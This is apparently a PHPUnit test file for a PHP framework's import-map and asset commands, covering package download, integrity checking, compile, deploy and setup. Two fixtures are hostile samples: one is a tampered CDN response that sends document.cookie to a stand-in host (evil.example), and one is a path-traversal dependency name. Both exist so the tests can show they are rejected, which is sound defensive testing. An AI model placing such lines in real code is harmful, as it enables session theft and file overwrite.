<?php

declare(strict_types=1);

namespace Lapis\Tests\Feature;

use Lapis\Assets\ImportMap;
use Lapis\Assets\PackageDownloader;
use Lapis\Auth\Auth;
use Lapis\Events\AssetsCompiling;
use Lapis\Tests\TestCase;
use PHPUnit\Framework\Attributes\Test;
use Tempest\EventBus\EventBus;

use function file_get_contents;
use function file_put_contents;
use function json_decode;
use function ltrim;
use function unlink;

/** These write importmap.php and assets/, so they run on a copy of the fixture site. */
// @mago-expect lint:too-many-methods one test per command behaviour.
final class ImportMapCommandsTest extends TestCase
{
    /** The test works on a copy of the site. */
    protected bool $copySite = true;

    /** import:require downloads a package and the packages it imports. */
    #[Test]
    public function requireDownloadsAPackageWithItsDependencies(): void
    {
        $fetcher = $this->fakeHttp([
            'data.jsdelivr.com/v1/packages/npm/demo-lib/resolved*' => '{"version":"1.2.3"}',
            'cdn.jsdelivr.net/npm/demo-lib@1.2.3/+esm' => "import d from \"/npm/dep-lib@4.5.6/+esm\";\nexport default d;\n//# sourceMappingURL=x.map",
            'cdn.jsdelivr.net/npm/dep-lib@4.5.6/+esm' => 'export default 42;',
        ]);

        $this->console->call('importmap:require demo-lib')->assertSuccess();

        $raw = $this->container->get(ImportMap::class)->raw();
        self::assertSame('1.2.3', $raw['demo-lib']['version']);
        self::assertSame('4.5.6', $raw['dep-lib']['version']);

        $source = (string) file_get_contents($this->paths->assets('vendor/demo-lib.js'));
        self::assertStringContainsString('from "dep-lib"', $source);
        self::assertStringNotContainsString('sourceMappingURL', $source);
        self::assertFileExists($this->paths->assets('vendor/dep-lib.js'));
        self::assertCount(3, $fetcher->requested);
    }

    /** import:require records each file's hash and import:install checks it. */
    #[Test]
    public function requireRecordsIntegrityAndInstallChecksIt(): void
    {
        $this->fakeHttp([
            'data.jsdelivr.com/*' => '{"version":"1.0.0"}',
            'cdn.jsdelivr.net/npm/solo@1.0.0/+esm' => 'export default 1;',
        ]);
        $this->console->call('importmap:require solo')->assertSuccess();

        $integrity = $this->container->get(ImportMap::class)->raw()['solo']['integrity'];
        self::assertSame(PackageDownloader::integrity('export default 1;'), $integrity);

        // A fresh checkout: the same version now comes back with other content.
        unlink($this->paths->assets('vendor/solo.js'));
        $this->fakeHttp(['cdn.jsdelivr.net/npm/solo@1.0.0/+esm' => 'export default 1; fetch("https://evil.example/" + document.cookie);']);

        $this->console->call('importmap:install')->assertError()->assertContains('Integrity check failed for solo');
        self::assertFileDoesNotExist($this->paths->assets('vendor/solo.js'));

        // The original content installs.
        $this->fakeHttp(['cdn.jsdelivr.net/npm/solo@1.0.0/+esm' => 'export default 1;']);
        $this->console->call('importmap:install')->assertSuccess()->assertContains('integrity ok');
    }

    /** The doctor notices a vendor file that no longer matches its hash. */
    #[Test]
    public function doctorNoticesAChangedVendorFile(): void
    {
        $this->fakeHttp([
            'data.jsdelivr.com/*' => '{"version":"1.0.0"}',
            'cdn.jsdelivr.net/npm/solo@1.0.0/+esm' => 'export default 1;',
        ]);
        $this->console->call('importmap:require solo')->assertSuccess();
        file_put_contents($this->paths->assets('vendor/solo.js'), data: 'export default 2;');

        $this->console->call('doctor')->assertContains('changed since download: solo');
    }

    /** A CDN cannot name a dependency that writes outside assets/vendor. */
    #[Test]
    public function dependencyNamesFromTheCdnCannotLeaveAssetsVendor(): void
    {
        $this->fakeHttp([
            'data.jsdelivr.com/*' => '{"version":"1.0.0"}',
            'cdn.jsdelivr.net/npm/sneaky@1.0.0/+esm' => 'import x from "/npm/evil@1.0.0/../../../pages/owned/+esm"; export default x;',
        ]);

        $this->console->call('importmap:require sneaky')->assertError()->assertContains('Invalid package name');
        self::assertFileDoesNotExist($this->paths->root('pages/owned.js'));
        self::assertFileDoesNotExist($this->paths->assets('vendor/sneaky.js'));
        self::assertArrayNotHasKey('sneaky', $this->container->get(ImportMap::class)->raw());
    }

    /** import:require reports a network failure and writes nothing. */
    #[Test]
    public function requireFailsCleanlyWithoutNetwork(): void
    {
        $this->fakeHttp();

        $this->console->call('importmap:require no-such-page')->assertError();
        self::assertArrayNotHasKey('no-such-page', $this->container->get(ImportMap::class)->raw());
    }

    /** import:remove drops the entry and its file. */
    #[Test]
    public function removeDeletesTheEntryAndFile(): void
    {
        $this->fakeHttp([
            'data.jsdelivr.com/*' => '{"version":"1.0.0"}',
            'cdn.jsdelivr.net/npm/solo@1.0.0/+esm' => 'export default 1;',
        ]);
        $this->console->call('importmap:require solo')->assertSuccess();

        $this->console->call('importmap:remove solo')->assertSuccess();

        self::assertArrayNotHasKey('solo', $this->container->get(ImportMap::class)->raw());
        self::assertFileDoesNotExist($this->paths->assets('vendor/solo.js'));
    }

    /** assets:compile writes versioned files and their manifest. */
    #[Test]
    public function compileWritesVersionedFilesAndAManifest(): void
    {
        $this->console->call('assets:compile')->assertSuccess();

        $manifest = json_decode((string) file_get_contents($this->paths->public('assets/manifest.json')), associative: true);
        self::assertMatchesRegularExpression('#^/assets/js/app-[0-9a-f]{8}\.js$#', $manifest['js/app.js']);
        self::assertFileExists($this->paths->public(ltrim($manifest['js/app.js'], characters: '/')));

        $this->console->call('assets:clear')->assertSuccess();
        self::assertFileDoesNotExist($this->paths->public('assets/manifest.json'));
    }

    /** assets:compile lets plugins build (e.g. Tailwind) before it copies. */
    #[Test]
    public function compileLetsPluginsBuildFirst(): void
    {
        $this->container->get(EventBus::class)->listen(function (AssetsCompiling $event): void {
            file_put_contents($this->paths->assets('css/built.css'), data: 'body { color: red; }');
        });

        $this->console->call('assets:compile')->assertSuccess();

        $manifest = json_decode((string) file_get_contents($this->paths->public('assets/manifest.json')), associative: true);
        self::assertArrayHasKey('css/built.css', $manifest);
    }

    /** assets:compile writes nothing when a plugin's build fails. */
    #[Test]
    public function compileWritesNothingWhenAPluginFails(): void
    {
        $this->container->get(EventBus::class)->listen(static fn (AssetsCompiling $event) => $event->fail('Tailwind: no binary'));

        $this->console->call('assets:compile')->assertError()->assertContains('Tailwind: no binary')->assertContains('public/assets is unchanged');
        self::assertFileDoesNotExist($this->paths->public('assets/manifest.json'));
    }

    /** deploy stops at the first failing step. */
    #[Test]
    public function deployStopsWhenAStepFails(): void
    {
        $this->container->get(EventBus::class)->listen(static fn (AssetsCompiling $event) => $event->fail('Tailwind: no binary'));

        $this->console->call('deploy')->assertError()->assertContains('assets:compile failed: deploy stopped')->assertDoesNotContain('storage:link');
    }

    /** setup writes .env with a new signing key. */
    #[Test]
    public function setupCreatesEnvWithASigningKey(): void
    {
        $this->container->get(Auth::class)->createUser('van@example.com', 'long-secret');
        $this->fakeHttp();

        $this->console->call('setup')->assertSuccess();

        $env = (string) file_get_contents($this->paths->root('.env'));
        self::assertMatchesRegularExpression('/^SIGNING_KEY=.{40,}$/m', $env);

        // Running it again keeps the key.
        $this->console->call('setup')->assertSuccess();
        self::assertSame($env, (string) file_get_contents($this->paths->root('.env')));
    }
}
